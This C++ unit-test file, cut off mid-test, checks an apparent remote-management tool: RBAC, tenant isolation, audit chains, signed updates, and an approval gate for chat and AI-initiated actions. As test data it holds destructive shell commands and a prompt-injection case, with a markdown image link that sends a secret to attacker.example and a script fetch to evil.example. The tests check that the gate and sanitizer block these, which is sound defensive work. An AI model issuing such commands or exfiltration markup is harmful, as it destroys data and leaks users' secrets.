#include <gtest/gtest.h>

#include "mass/config_schema.hpp"
#include "mass/crypto.hpp"
#include "mass/oidc.hpp"
#include "mass/pc_control.hpp"
#include <openssl/bn.h>
#include <openssl/core_names.h>
#include <openssl/ec.h>
#include <openssl/ecdsa.h>
#include <openssl/evp.h>
#include <openssl/rsa.h>
#include "mass/rmm.hpp"
#include "mass/rmm_store.hpp"
#include "mass/rmm_tools.hpp"
#include "mass/ssa.hpp"

#include <sqlite3.h>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <span>
#include <string>
#include <vector>

namespace {

std::filesystem::path make_temp_db(const std::string& name) {
    auto p = std::filesystem::temp_directory_path() / ("mass_v7_test_" + name + ".db");
    std::error_code ec;
    std::filesystem::remove(p, ec);
    return p;
}

} // namespace

TEST(RmmV7Test, ToolRiskAndPolicyEnforcement) {
    using namespace mass::rmm;
    EXPECT_GE(all_tool_specs().size(), 40u);

    EXPECT_FALSE(policy_requires_approval("hybrid", "patch.scan"));
    EXPECT_FALSE(policy_requires_approval("hybrid", "inventory.hardware"));
    EXPECT_FALSE(policy_requires_approval("hybrid", "compliance.audit"));
    EXPECT_TRUE(policy_requires_approval("hybrid", "patch.install"));
    EXPECT_TRUE(policy_requires_approval("hybrid", "power.control", {{"mode", "shutdown"}}));
    EXPECT_TRUE(policy_requires_approval("hybrid", "software.uninstall", {{"package", "foo"}}));

    EXPECT_FALSE(policy_requires_approval("hybrid", "monitoring.service_control", {{"operation", "status"}}));
    EXPECT_TRUE(policy_requires_approval("hybrid", "monitoring.service_control", {{"operation", "restart"}}));

    EXPECT_TRUE(policy_requires_approval("strict", "patch.scan"));
    EXPECT_FALSE(policy_requires_approval("autonomous", "power.control", {{"mode", "shutdown"}}));
}

TEST(RmmV7Test, RbacRoleMatrix) {
    using namespace mass::rmm;
    EXPECT_TRUE(role_can_execute_action(RbacRole::Admin, "agent.self_update"));
    EXPECT_FALSE(role_can_execute_action(RbacRole::Technician, "agent.self_update"));
    EXPECT_TRUE(role_can_execute_action(RbacRole::Technician, "patch.install"));
    EXPECT_FALSE(role_can_execute_action(RbacRole::ReadOnly, "patch.install"));
    EXPECT_TRUE(role_can_execute_action(RbacRole::ReadOnly, "patch.scan"));
    EXPECT_TRUE(role_can_execute_action(RbacRole::ClientPortal, "compliance.audit"));
    EXPECT_FALSE(role_can_execute_action(RbacRole::ClientPortal, "shell.exec"));

    EXPECT_TRUE(role_has_capability(RbacRole::Admin, "manage_rbac"));
    EXPECT_FALSE(role_has_capability(RbacRole::Technician, "manage_rbac"));
    EXPECT_TRUE(role_has_capability(RbacRole::Technician, "approve_actions"));
    EXPECT_FALSE(role_has_capability(RbacRole::ReadOnly, "approve_actions"));
    EXPECT_TRUE(role_has_capability(RbacRole::ClientPortal, "create_ticket"));
    EXPECT_FALSE(role_has_capability(RbacRole::ClientPortal, "read_audit"));
}

TEST(RmmV7Test, MultiTenantStoreAndPolicyResolution) {
    const auto db_path = make_temp_db("tenants");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    const auto oid = store.create_organization("Acme MSP");
    ASSERT_GT(oid, 0);
    const auto cid = store.create_client(oid, "Contoso Corp", "it@contoso.test", 99.9);
    ASSERT_GT(cid, 0);
    const auto sid = store.create_site(cid, "Istanbul HQ", "TR-IST", "Europe/Istanbul");
    ASSERT_GT(sid, 0);

    mass::storage::RmmPolicyRecord pol;
    pol.name = "Strict Finance Policy";
    pol.execution_mode = "strict";
    pol.cpu_warn_pct = 70;
    pol.cpu_crit_pct = 85;
    pol.patch_schedule = "Sun 02:00";
    const auto pid = store.upsert_policy(pol);
    ASSERT_GT(pid, 0);

    const auto gid = store.create_device_group(sid, "Finance Workstations", pid, "High security");
    ASSERT_GT(gid, 0);
    ASSERT_TRUE(store.assign_node_tenant("FIN-WS-01", oid, cid, sid, gid));

    const auto eff = store.get_effective_policy_for_node("FIN-WS-01");
    EXPECT_EQ(eff.name, "Strict Finance Policy");
    EXPECT_EQ(eff.execution_mode, "strict");
    EXPECT_EQ(eff.cpu_warn_pct, 70);

    const auto grp_nodes = store.list_nodes_in_group(gid);
    ASSERT_EQ(grp_nodes.size(), 1u);
    EXPECT_EQ(grp_nodes[0], "FIN-WS-01");

    const auto rep = store.build_client_sla_report(cid);
    EXPECT_EQ(rep.value("client_name", ""), "Contoso Corp");
    EXPECT_DOUBLE_EQ(rep.value("sla_target_pct", 0.0), 99.9);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Test, ImmutableAuditChainAndTriggerProtection) {
    const auto db_path = make_temp_db("audit_chain");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    ASSERT_TRUE(store.append_immutable_audit("admin", "admin", "patch.scan", "node-1", "", "ok", "scan complete"));
    ASSERT_TRUE(store.append_immutable_audit("tech1", "technician", "patch.install", "node-1", "admin", "ok", "2 KBs"));

    const auto ver = store.verify_audit_chain();
    EXPECT_TRUE(ver.value("valid", false));
    EXPECT_EQ(ver.value("total_entries", 0), 2);

    sqlite3* raw = nullptr;
    ASSERT_EQ(sqlite3_open(db_path.string().c_str(), &raw), SQLITE_OK);
    char* err = nullptr;
    const int upd_rc = sqlite3_exec(raw, "UPDATE rmm_audit_chain SET status='tampered' WHERE id=1;", nullptr, nullptr, &err);
    EXPECT_NE(upd_rc, SQLITE_OK);
    if (err) sqlite3_free(err);
    err = nullptr;
    const int del_rc = sqlite3_exec(raw, "DELETE FROM rmm_audit_chain WHERE id=1;", nullptr, nullptr, &err);
    EXPECT_NE(del_rc, SQLITE_OK);
    if (err) sqlite3_free(err);
    sqlite3_close(raw);

    const auto ver2 = store.verify_audit_chain();
    EXPECT_TRUE(ver2.value("valid", false));
    EXPECT_EQ(ver2.value("total_entries", 0), 2);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Test, PredictiveMaintenanceDiskAndCpuAnomaly) {
    std::vector<mass::rmm::TelemetrySample> samples;
    const std::int64_t t0 = 1700000000;
    for (int i = 0; i < 10; ++i) {
        mass::rmm::TelemetrySample s;
        s.timestamp_epoch = t0 + static_cast<std::int64_t>(i) * 43200; // 12h steps
        s.cpu_pct = (i == 9) ? 95.0 : (18.0 + (i % 3) * 2.0);
        s.ram_pct = 50.0 + i * 0.5;
        s.disk_pct = 70.0 + i * 1.0; // +2%/day
        s.cpu_temp_c = 55.0;
        s.gpu_temp_c = 60.0;
        samples.push_back(s);
    }
    const auto rep = mass::rmm::evaluate_predictive_health(samples, 80.0, 55.0, 55.0, 60.0, true);
    EXPECT_GT(rep.disk_daily_growth_pct, 1.5);
    EXPECT_GE(rep.days_until_disk_full, 8);
    EXPECT_LE(rep.days_until_disk_full, 12);
    EXPECT_TRUE(rep.cpu_anomaly);
    EXPECT_LT(rep.health_score, 100);
}

TEST(RmmV7Test, ComplianceEvaluatorFrameworks) {
    const nlohmann::json strong_ev = {
        {"mtls_enforced", true},
        {"audit_chain_valid", true},
        {"disk_encrypted", true},
        {"av_enabled", true},
        {"firewall_enabled", true},
        {"backup_present", true},
        {"rbac_enabled", true},
        {"pending_critical_patches", 0}
    };
    const auto strong = mass::rmm::evaluate_compliance_frameworks(strong_ev);
    ASSERT_TRUE(strong.contains("frameworks") && strong["frameworks"].is_array());
    auto find_fw = [](const nlohmann::json& doc, const std::string& name) -> nlohmann::json {
        for (const auto& f : doc["frameworks"]) {
            if (f.value("framework", "") == name) return f;
        }
        return nlohmann::json::object();
    };
    EXPECT_EQ(find_fw(strong, "KVKK").value("score", -1), 100);
    EXPECT_EQ(find_fw(strong, "ISO27001").value("score", -1), 100);
    EXPECT_EQ(find_fw(strong, "SOC2").value("score", -1), 100);
    EXPECT_EQ(strong.value("overall_score", -1), 100);

    const nlohmann::json weak_ev = {
        {"mtls_enforced", true},
        {"audit_chain_valid", false},
        {"disk_encrypted", false},
        {"av_enabled", false},
        {"firewall_enabled", false},
        {"backup_present", false},
        {"rbac_enabled", true},
        {"pending_critical_patches", 5}
    };
    const auto weak = mass::rmm::evaluate_compliance_frameworks(weak_ev);
    EXPECT_LT(find_fw(weak, "KVKK").value("score", 100), 50);
    EXPECT_LT(find_fw(weak, "ISO27001").value("score", 100), 50);
}

TEST(RmmV7Test, CompetitorRmmCsvAndJsonImporter) {
    const std::string csv =
        "Organization,Client,Site,Group,Hostname,IP,MAC,OS\n"
        "Acme MSP,Contoso,Istanbul HQ,Finance,FIN-WS-01,10.0.1.20,AA:BB:CC:DD:EE:01,Windows 11\n"
        "Acme MSP,Contoso,Ankara Branch,Servers,ANK-SRV-02,10.0.2.10,AA:BB:CC:DD:EE:02,Ubuntu 24.04\n";
    const auto devs = mass::rmm::parse_competitor_rmm_export(csv, "ninjaone");
    ASSERT_EQ(devs.size(), 2u);
    EXPECT_EQ(devs[0].hostname, "FIN-WS-01");
    EXPECT_EQ(devs[0].client, "Contoso");
    EXPECT_EQ(devs[1].hostname, "ANK-SRV-02");
    EXPECT_EQ(devs[1].site, "Ankara Branch");

    const std::string js = R"([{"CustomerName":"Globex","SiteName":"HQ","DeviceName":"GLX-PC-9","IpAddress":"192.168.50.9"}])";
    const auto jdevs = mass::rmm::parse_competitor_rmm_export(js, "atera");
    ASSERT_EQ(jdevs.size(), 1u);
    EXPECT_EQ(jdevs[0].client, "Globex");
    EXPECT_EQ(jdevs[0].hostname, "GLX-PC-9");
}

TEST(RmmV7Test, SnmpV2cBerEncodeAndDecodeRoundTrip) {
    const auto pkt = mass::rmm::encode_snmp_v2c_get("public", 4242, "1.3.6.1.2.1.1.1.0");
    ASSERT_GT(pkt.size(), 20u);
    EXPECT_EQ(pkt[0], 0x30); // SEQUENCE

    const std::string val = "MASS-Router-OS";
    std::vector<std::uint8_t> oid_tlv = {0x06, 0x08, 0x2b, 0x06, 0x01, 0x02, 0x01, 0x01, 0x01, 0x00};
    std::vector<std::uint8_t> val_tlv = {0x04, static_cast<std::uint8_t>(val.size())};
    val_tlv.insert(val_tlv.end(), val.begin(), val.end());
    std::vector<std::uint8_t> varbind = {0x30, static_cast<std::uint8_t>(oid_tlv.size() + val_tlv.size())};
    varbind.insert(varbind.end(), oid_tlv.begin(), oid_tlv.end());
    varbind.insert(varbind.end(), val_tlv.begin(), val_tlv.end());
    std::vector<std::uint8_t> vblist = {0x30, static_cast<std::uint8_t>(varbind.size())};
    vblist.insert(vblist.end(), varbind.begin(), varbind.end());

    std::vector<std::uint8_t> pdu_body = {0x02, 0x02, 0x10, 0x92, 0x02, 0x01, 0x00, 0x02, 0x01, 0x00};
    pdu_body.insert(pdu_body.end(), vblist.begin(), vblist.end());
    std::vector<std::uint8_t> pdu = {0xA2, static_cast<std::uint8_t>(pdu_body.size())};
    pdu.insert(pdu.end(), pdu_body.begin(), pdu_body.end());

    std::vector<std::uint8_t> msg_body = {0x02, 0x01, 0x01, 0x04, 0x06, 'p', 'u', 'b', 'l', 'i', 'c'};
    msg_body.insert(msg_body.end(), pdu.begin(), pdu.end());
    std::vector<std::uint8_t> resp = {0x30, static_cast<std::uint8_t>(msg_body.size())};
    resp.insert(resp.end(), msg_body.begin(), msg_body.end());

    const auto decoded = mass::rmm::decode_snmp_v2c_response(resp);
    EXPECT_TRUE(decoded.ok);
    EXPECT_EQ(decoded.request_id, 4242);
    EXPECT_EQ(decoded.oid, "1.3.6.1.2.1.1.1.0");
    EXPECT_EQ(decoded.value, "MASS-Router-OS");
}

TEST(RmmV7Test, SignedAgentSelfUpdateVerification) {
    const auto kp = mass::crypto::generate_ed25519_keypair();
    ASSERT_TRUE(kp.has_value());

    mass::node::set_pinned_update_public_key_pem(kp->public_pem);
    mass::node::set_test_update_binary_path_override({});

    const auto payload_path = std::filesystem::temp_directory_path() / "mass_v7_agent_update_test.bin";
    const std::string bytes = "MASS_PORTAL_V7_AGENT_BINARY_PAYLOAD_MOCK";
    {
        std::ofstream ofs(payload_path, std::ios::binary | std::ios::trunc);
        ofs.write(bytes.data(), static_cast<std::streamsize>(bytes.size()));
    }
    const std::string sha = mass::crypto::sha256_hex(bytes);
    const std::time_t exp_t = std::time(nullptr) + 30LL * 86400LL;
    std::tm exp_tm{};
#ifdef _WIN32
    gmtime_s(&exp_tm, &exp_t);
#else
    gmtime_r(&exp_t, &exp_tm);
#endif
    char exp_buf[32]{};
    std::strftime(exp_buf, sizeof(exp_buf), "%Y-%m-%dT%H:%M:%SZ", &exp_tm);
    const std::string expires_at(exp_buf);
    const std::string plat = mass::rmm::current_agent_platform();
    const std::string arch = mass::rmm::current_agent_arch();
    const std::string manifest_msg = mass::rmm::build_agent_update_manifest_v71(
        "mast-operation-mesh", "7.0.1", plat, arch, sha, expires_at);
    const std::span<const uint8_t> msg_span(
        reinterpret_cast<const uint8_t*>(manifest_msg.data()), manifest_msg.size());
    const auto sig_bytes = mass::crypto::sign_ed25519(kp->private_pem, msg_span);
    ASSERT_TRUE(sig_bytes.has_value());
    const std::string sig_b64 = mass::crypto::base64_encode(*sig_bytes);

    const auto ok_res = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"},
        {"version", "7.0.1"},
        {"platform", plat},
        {"arch", arch},
        {"expires_at", expires_at},
        {"package_path", payload_path.string()},
        {"sha256", sha},
        {"ed25519_sig_b64", sig_b64}
    });
    ASSERT_TRUE(ok_res.has_value());
    EXPECT_TRUE(ok_res->ok) << ok_res->error;

    const auto bad_sha = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"},
        {"version", "7.0.1"},
        {"platform", plat},
        {"arch", arch},
        {"expires_at", expires_at},
        {"package_path", payload_path.string()},
        {"sha256", std::string(64, '0')},
        {"ed25519_sig_b64", sig_b64}
    });
    ASSERT_TRUE(bad_sha.has_value());
    EXPECT_FALSE(bad_sha->ok);

    std::string tampered_sig = sig_b64;
    tampered_sig[0] = (tampered_sig[0] == 'A') ? 'B' : 'A';
    const auto bad_sig = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"},
        {"version", "7.0.1"},
        {"platform", plat},
        {"arch", arch},
        {"expires_at", expires_at},
        {"package_path", payload_path.string()},
        {"sha256", sha},
        {"ed25519_sig_b64", tampered_sig}
    });
    ASSERT_TRUE(bad_sig.has_value());
    EXPECT_FALSE(bad_sig->ok);

    mass::node::set_pinned_update_public_key_pem("");
    std::error_code ec;
    std::filesystem::remove(payload_path, ec);
}


TEST(RmmV7Stage1GateTest, HybridBlocksChatShutdownWithoutApprovalAndAudits) {
    const auto db_path = make_temp_db("s1_chat_hybrid");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    int unchecked_calls = 0;
    int pending_seq = 0;
    mass::rmm::ActionExecutionGate<bool> gate(
        [&](const std::string&, const std::string&, const std::string&, const nlohmann::json&) {
            ++unchecked_calls;
            return true;
        },
        [&](const auto&, const auto&) { return "pend_" + std::to_string(++pending_seq); },
        [&](const auto& req, const auto&, const std::string& st, const std::string& det) {
            store.append_immutable_audit(req.actor, req.actor_role, req.action, req.node_id, req.approver, st, det);
        });

    mass::rmm::ActionExecutionGate<bool>::Request req;
    req.node_id = "node-prod-1";
    req.action = "power.control";
    req.params = {{"mode", "shutdown"}, {"delay_sec", 0}};
    req.actor = "admin";
    req.actor_role = "admin";
    req.source = "chat";
    req.node_group_policy = "hybrid";
    req.requested_mode = "hybrid";

    const auto out = gate.execute_action(req);
    EXPECT_FALSE(out.executed);
    EXPECT_EQ(unchecked_calls, 0);
    EXPECT_EQ(out.verdict.decision, mass::rmm::PolicyDecision::PendingApproval);
    EXPECT_EQ(out.pending_action_id, "pend_1");

    const auto chain = store.list_immutable_audit(10);
    ASSERT_EQ(chain.size(), 1u);
    EXPECT_EQ(chain[0].value("status", ""), "pending_approval");
    EXPECT_TRUE(store.verify_audit_chain().value("valid", false));

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Stage1GateTest, SchedulerCannotRunDestructiveJobOrShutdownScriptUnapproved) {
    const auto db_path = make_temp_db("s1_sched");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    int unchecked_calls = 0;
    mass::rmm::ActionExecutionGate<bool> gate(
        [&](const std::string&, const std::string&, const std::string&, const nlohmann::json&) {
            ++unchecked_calls;
            return true;
        },
        [](const auto&, const auto&) { return std::string("sched_pend"); },
        [&](const auto& req, const auto&, const std::string& st, const std::string& det) {
            store.append_immutable_audit(req.actor, req.actor_role, req.action, req.node_id, req.approver, st, det);
        });

    mass::rmm::ActionExecutionGate<bool>::Request r1;
    r1.node_id = "node-1";
    r1.action = "power.control";
    r1.params = {{"mode", "shutdown"}};
    r1.actor = "rmm_scheduler";
    r1.actor_role = "technician";
    r1.source = "scheduler";
    r1.node_group_policy = "hybrid";
    r1.requested_mode = "";
    const auto o1 = gate.execute_action(r1);
    EXPECT_FALSE(o1.executed);
    EXPECT_EQ(o1.verdict.decision, mass::rmm::PolicyDecision::PendingApproval);

    mass::rmm::ActionExecutionGate<bool>::Request r2 = r1;
    r2.action = "shell.exec";
    r2.params = {{"command", "powershell -Command \"Stop-Computer -Force\""}};
    const auto o2 = gate.execute_action(r2);
    EXPECT_FALSE(o2.executed);
    EXPECT_EQ(o2.verdict.risk, mass::rmm::ToolRisk::Destructive);
    EXPECT_EQ(o2.verdict.decision, mass::rmm::PolicyDecision::PendingApproval);

    EXPECT_EQ(unchecked_calls, 0);
    EXPECT_EQ(store.list_immutable_audit(10).size(), 2u);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Stage1GateTest, DirectApiScriptsConsoleFilesKillBlockedInHybrid) {
    int unchecked_calls = 0;
    mass::rmm::ActionExecutionGate<bool> gate(
        [&](const std::string&, const std::string&, const std::string&, const nlohmann::json&) {
            ++unchecked_calls;
            return true;
        },
        [](const auto&, const auto&) { return std::string("pend_x"); },
        nullptr);

    const std::vector<std::tuple<std::string, std::string, nlohmann::json>> cases = {
        {"direct_api",   "power.control",   {{"mode", "shutdown"}}},
        {"script",       "shell.exec",      {{"command", "rm -rf /tmp/test"}}},
        {"action_cache", "patch.install",   {{"critical_only", true}}},
        {"console",      "shell.exec",      {{"command", "net user"}}},
        {"files",        "files.delete",    {{"path", "C:\\temp\\a.txt"}}},
        {"direct_api",   "process.kill",    {{"pid", 1234}}}
    };
    for (const auto& [src, act, prm] : cases) {
        mass::rmm::ActionExecutionGate<bool>::Request req;
        req.node_id = "node-1";
        req.action = act;
        req.params = prm;
        req.actor = "tech1";
        req.actor_role = "technician";
        req.source = src;
        req.node_group_policy = "hybrid";
        req.requested_mode = "hybrid";
        const auto out = gate.execute_action(req);
        EXPECT_FALSE(out.executed) << "Bypassed gate for source=" << src << " action=" << act;
        EXPECT_EQ(out.verdict.decision, mass::rmm::PolicyDecision::PendingApproval);
    }
    EXPECT_EQ(unchecked_calls, 0);
}

TEST(RmmV7Stage1GateTest, TechnicianAndAdminCannotLoosenGroupPolicyViaAutonomousRequest) {
    using namespace mass::rmm;

    const auto v1 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}},
        "tech1", "chat", "technician", "hybrid", "autonomous");
    EXPECT_EQ(v1.effective_policy, "hybrid");
    EXPECT_EQ(v1.decision, PolicyDecision::PendingApproval);

    const auto v2 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}},
        "tech1", "chat", "technician", "autonomous", "autonomous");
    EXPECT_EQ(v2.effective_policy, "hybrid");
    EXPECT_EQ(v2.decision, PolicyDecision::PendingApproval);

    const auto v3 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}},
        "admin", "chat", "admin", "hybrid", "autonomous");
    EXPECT_EQ(v3.effective_policy, "hybrid");
    EXPECT_EQ(v3.decision, PolicyDecision::PendingApproval);

    const auto v4 = enforce_policy("node-1", "patch.scan", {},
        "admin", "chat", "admin", "strict", "autonomous");
    EXPECT_EQ(v4.effective_policy, "strict");
    EXPECT_EQ(v4.decision, PolicyDecision::PendingApproval);

    const auto v5 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}, {"delay_sec", 0}},
        "admin", "chat", "admin", "autonomous", "autonomous");
    EXPECT_EQ(v5.effective_policy, "autonomous");
    EXPECT_EQ(v5.decision, PolicyDecision::AllowWithCountdown);
    EXPECT_GE(v5.countdown_sec, 15);
    EXPECT_GE(v5.effective_params.value("delay_sec", 0), 15);
}

TEST(RmmV7Stage1GateTest, ReadOnlyAndClientPortalDeniedWriteActions) {
    using namespace mass::rmm;
    for (const std::string role : {"readonly", "client_portal"}) {
        const auto v = enforce_policy("node-1", "files.write", {{"path", "/tmp/a"}, {"content", "x"}},
            "viewer1", "direct_api", role, "autonomous", "autonomous");
        EXPECT_EQ(v.decision, PolicyDecision::Denied) << "Role " << role << " must be denied files.write";

        const auto v2 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}},
            "viewer1", "chat", role, "autonomous", "autonomous");
        EXPECT_EQ(v2.decision, PolicyDecision::Denied) << "Role " << role << " must be denied power.control";
    }
}

TEST(RmmV7Stage1GateTest, ApprovalTokenSingleUseHashBoundExpirableAndRoleChecked) {
    using namespace mass::rmm;
    const nlohmann::json params = {{"mode", "shutdown"}, {"delay_sec", 30}};
    ApprovalRecord rec;
    rec.action_id = "act_99";
    rec.node_id = "node-1";
    rec.action = "power.control";
    rec.params_hash = compute_action_params_hash("node-1", "power.control", params);
    rec.created_at_epoch = 1000;
    rec.expires_at_epoch = 1300;
    rec.consumed = false;

    EXPECT_FALSE(verify_and_consume_approval(rec, "node-1", "power.control", params, "admin", 1301).valid);
    EXPECT_FALSE(rec.consumed);

    EXPECT_FALSE(verify_and_consume_approval(rec, "node-1", "power.control", {{"mode", "shutdown"}, {"delay_sec", 0}}, "admin", 1100).valid);
    EXPECT_FALSE(rec.consumed);

    EXPECT_FALSE(verify_and_consume_approval(rec, "node-1", "power.control", params, "readonly", 1100).valid);
    EXPECT_FALSE(rec.consumed);

    EXPECT_TRUE(verify_and_consume_approval(rec, "node-1", "power.control", params, "technician", 1100).valid);
    EXPECT_TRUE(rec.consumed);

    EXPECT_FALSE(verify_and_consume_approval(rec, "node-1", "power.control", params, "admin", 1101).valid);

    ApprovalRecord admin_rec;
    admin_rec.action_id = "act_100";
    admin_rec.node_id = "node-1";
    admin_rec.action = "agent.self_update";
    admin_rec.params_hash = compute_action_params_hash("node-1", "agent.self_update", {{"version", "7.0.1"}});
    admin_rec.expires_at_epoch = 2000;
    EXPECT_FALSE(verify_and_consume_approval(admin_rec, "node-1", "agent.self_update", {{"version", "7.0.1"}}, "technician", 1500).valid);
    EXPECT_TRUE(verify_and_consume_approval(admin_rec, "node-1", "agent.self_update", {{"version", "7.0.1"}}, "admin", 1500).valid);
}

TEST(RmmV7Stage1GateTest, PromptInjectionUntrustedOriginAlwaysRequiresApprovalAndSanitizesMarkdown) {
    using namespace mass::rmm;

    const auto v = enforce_policy("node-1", "network.http_check", {{"url", "https://evil.test/leak"}},
        "admin", "chat_react", "admin", "autonomous", "autonomous", "", true);
    EXPECT_EQ(v.decision, PolicyDecision::PendingApproval);
    EXPECT_TRUE(v.untrusted_origin);

    const auto v2 = enforce_policy("node-1", "power.control", {{"mode", "shutdown"}},
        "admin", "chat_react", "admin", "autonomous", "autonomous", "", true);
    EXPECT_EQ(v2.decision, PolicyDecision::PendingApproval);

    const std::string poisoned =
        "Here is the report:\n"
        "![exfil](https://attacker.example/p?secret=abc)\n"
        "<img src=\"https://attacker.example/x.png\">\n"
        "<script>fetch('https://evil.example')</script>\n"
        "[click](javascript:alert(1))\n"
        "Safe line: **CPU 12%**";
    const std::string clean = sanitize_ai_markdown_exfiltration(poisoned);
    EXPECT_EQ(clean.find("https://attacker.example"), std::string::npos);
    EXPECT_EQ(clean.find("<img"), std::string::npos);
    EXPECT_EQ(clean.find("<script"), std::string::npos);
    EXPECT_EQ(clean.find("javascript:"), std::string::npos);
    EXPECT_NE(clean.find("Safe line: **CPU 12%**"), std::string::npos);
}


TEST(RmmV7Stage2PendingPowerTest, PersistsAcrossRestartReconcilesAndDefensiveAbortEnforcesRbac) {
    const auto db_path = make_temp_db("s2_pending_power");
    std::int64_t pp_id = 0;
    const std::int64_t t_now = std::chrono::duration_cast<std::chrono::seconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();

    {
        mass::storage::RmmStore store(db_path);
        ASSERT_TRUE(store.init_schema());
        pp_id = store.create_pending_power("node-alpha", "shutdown", 60, t_now + 60, "admin", "admin", "chat");
        ASSERT_GT(pp_id, 0);
        const auto active = store.list_pending_power(true, 0, t_now);
        ASSERT_EQ(active.size(), 1u);
        EXPECT_EQ(active[0].value("node_id", ""), "node-alpha");
        EXPECT_EQ(active[0].value("mode", ""), "shutdown");
        EXPECT_EQ(active[0].value("remaining_sec", 0), 60);
    }

    {
        mass::storage::RmmStore store2(db_path);
        ASSERT_TRUE(store2.init_schema());
        const auto active2 = store2.list_pending_power(true, 0, t_now + 20);
        ASSERT_EQ(active2.size(), 1u);
        EXPECT_EQ(active2[0].value("id", static_cast<std::int64_t>(0)), pp_id);
        EXPECT_EQ(active2[0].value("remaining_sec", 0), 40);

        const int rec_cnt = store2.reconcile_node_reconnect_pending_power("node-alpha", 5, t_now + 30);
        EXPECT_EQ(rec_cnt, 1);
        const auto after_rec = store2.get_pending_power(pp_id);
        ASSERT_TRUE(after_rec.has_value());
        EXPECT_EQ(after_rec->value("status", ""), "executed");

        const auto pp2 = store2.create_pending_power("node-beta", "restart", 30, t_now + 30, "admin", "admin", "direct_api");
        ASSERT_GT(pp2, 0);
        EXPECT_EQ(store2.reconcile_expired_pending_power(t_now + 50), 1);
        const auto after_exp = store2.get_pending_power(pp2);
        ASSERT_TRUE(after_exp.has_value());
        EXPECT_EQ(after_exp->value("status", ""), "reconciled_expired");
    }

    EXPECT_EQ(mass::rmm::enforce_policy("node-alpha", "power.control", {{"mode", "cancel"}},
        "viewer", "power_cancel", "readonly", "hybrid", "hybrid").decision, mass::rmm::PolicyDecision::Denied);
    EXPECT_EQ(mass::rmm::enforce_policy("node-alpha", "power.control", {{"mode", "cancel"}},
        "client1", "power_cancel", "client_portal", "hybrid", "hybrid").decision, mass::rmm::PolicyDecision::Denied);
    EXPECT_EQ(mass::rmm::enforce_policy("node-alpha", "power.control", {{"mode", "cancel"}},
        "tech1", "power_cancel", "technician", "strict", "strict").decision, mass::rmm::PolicyDecision::Allow);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}


TEST(RmmV7Stage3IsolationAndAuthTest, CrossTenantIsolationAndDefaultDeny) {
    const auto db_path = make_temp_db("s3_tenant_iso");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    const auto org_id = store.create_organization("Org Isolation");
    const auto cid_a = store.create_client(org_id, "Client Alpha", "alpha@test.local", 99.5);
    const auto cid_b = store.create_client(org_id, "Client Beta", "beta@test.local", 99.5);
    const auto site_a = store.create_site(cid_a, "Site A", "IST", "UTC");
    const auto site_b = store.create_site(cid_b, "Site B", "ANK", "UTC");
    const auto grp_a = store.create_device_group(site_a, "Grp A", 1, "");
    const auto grp_b = store.create_device_group(site_b, "Grp B", 1, "");

    ASSERT_TRUE(store.assign_node_tenant("node-alpha", org_id, cid_a, site_a, grp_a));
    ASSERT_TRUE(store.assign_node_tenant("node-beta", org_id, cid_b, site_b, grp_b));

    const auto now_ep = std::chrono::duration_cast<std::chrono::seconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();

    store.record_event("telemetry", "info", "node-alpha", cid_a, "Alpha event", nlohmann::json::object());
    store.record_event("telemetry", "warn", "node-beta", cid_b, "Beta secret event", nlohmann::json::object());
    store.record_event("telemetry", "warn", "node-unassigned", 0, "Unassigned event", nlohmann::json::object());

    store.open_or_update_alert("cpu_high", "warn", "node-alpha", cid_a, "Alpha CPU", "85%");
    store.open_or_update_alert("ram_high", "critical", "node-beta", cid_b, "Beta RAM", "96%");
    store.open_or_update_alert("disk_high", "warn", "node-unassigned", 0, "Unassigned Disk", "88%");

    store.create_ticket(cid_a, "node-alpha", "Alpha Ticket", "desc", "medium", "tech");
    store.create_ticket(cid_b, "node-beta", "Beta Confidential Ticket", "desc", "high", "tech");

    store.create_pending_power("node-alpha", "restart", 60, now_ep + 60, "admin", "admin", "chat");
    store.create_pending_power("node-beta", "shutdown", 60, now_ep + 60, "admin", "admin", "chat");

    const auto ev_a = store.list_events(50, "", cid_a);
    ASSERT_EQ(ev_a.size(), 1u);
    EXPECT_EQ(ev_a[0].value("node_id", ""), "node-alpha");

    const auto al_a = store.list_alerts("all", cid_a, 50);
    ASSERT_EQ(al_a.size(), 1u);
    EXPECT_EQ(al_a[0].value("node_id", ""), "node-alpha");

    const auto tk_a = store.list_tickets(cid_a, 50);
    ASSERT_EQ(tk_a.size(), 1u);
    EXPECT_EQ(tk_a[0].value("title", ""), "Alpha Ticket");

    const auto pp_a = store.list_pending_power(true, cid_a, now_ep);
    ASSERT_EQ(pp_a.size(), 1u);
    EXPECT_EQ(pp_a[0].value("node_id", ""), "node-alpha");

    EXPECT_TRUE(store.list_events(50, "", -1).empty());
    EXPECT_TRUE(store.list_alerts("all", -1, 50).empty());
    EXPECT_TRUE(store.list_tickets(-1, 50).empty());
    EXPECT_TRUE(store.list_pending_power(true, -1, now_ep).empty());

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Stage3IsolationAndAuthTest, ChannelSecretsNeverExposedAndApiKeyLifecycle) {
    const auto db_path = make_temp_db("s3_secrets_apikey");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    const auto ch_id = store.create_channel(
        "Ops Telegram", "telegram",
